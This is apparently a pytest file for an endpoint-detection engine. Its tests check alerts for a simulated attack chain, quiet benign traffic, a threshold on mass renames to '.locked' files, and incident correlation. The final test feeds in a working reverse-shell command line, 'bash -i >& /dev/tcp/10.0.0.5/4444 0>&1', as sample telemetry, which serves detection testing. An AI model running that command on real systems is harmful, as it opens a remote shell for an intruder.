from edr.engine import Engine, correlate
from edr.telemetry import scenario, T0


def test_scenario_detects_full_kill_chain():
    alerts = Engine().run(scenario())
    ids = {a.rule_id for a in alerts}
    assert {"EDR-001", "EDR-002", "EDR-003", "EDR-004", "EDR-005", "EDR-006", "NET-001", "NET-002", "IDN-001"} <= ids
    assert len(alerts) == 9


def test_benign_noise_does_not_alert():
    alerts = Engine().run([e for e in scenario() if e["host"] != "WS-FIN-02" and not e.get("src_host")])
    assert alerts == []


def test_threshold_needs_enough_events():
    ev = [dict(ts=T0 + i, source="endpoint", event="file_rename", host="X", new_path=f"f{i}.locked") for i in range(19)]
    assert Engine().run(ev) == []
    ev.append(dict(ts=T0 + 30, source="endpoint", event="file_rename", host="X", new_path="last.locked"))
    assert [a.rule_id for a in Engine().run(ev)] == ["EDR-006"]


def test_correlation_builds_one_multi_source_incident():
    incs = correlate(Engine().run(scenario()))
    assert len(incs) == 1
    assert incs[0].host == "WS-FIN-02" and incs[0].severity == "critical"
    assert incs[0].sources == ["endpoint", "identity", "network"]


def test_reverse_shell_rule():
    ev = dict(ts=T0, source="endpoint", event="process_start", host="lnx", image="/usr/bin/bash", cmdline="bash -i >& /dev/tcp/10.0.0.5/4444 0>&1")
    assert [a.rule_id for a in Engine().run([ev])] == ["LNX-001"]
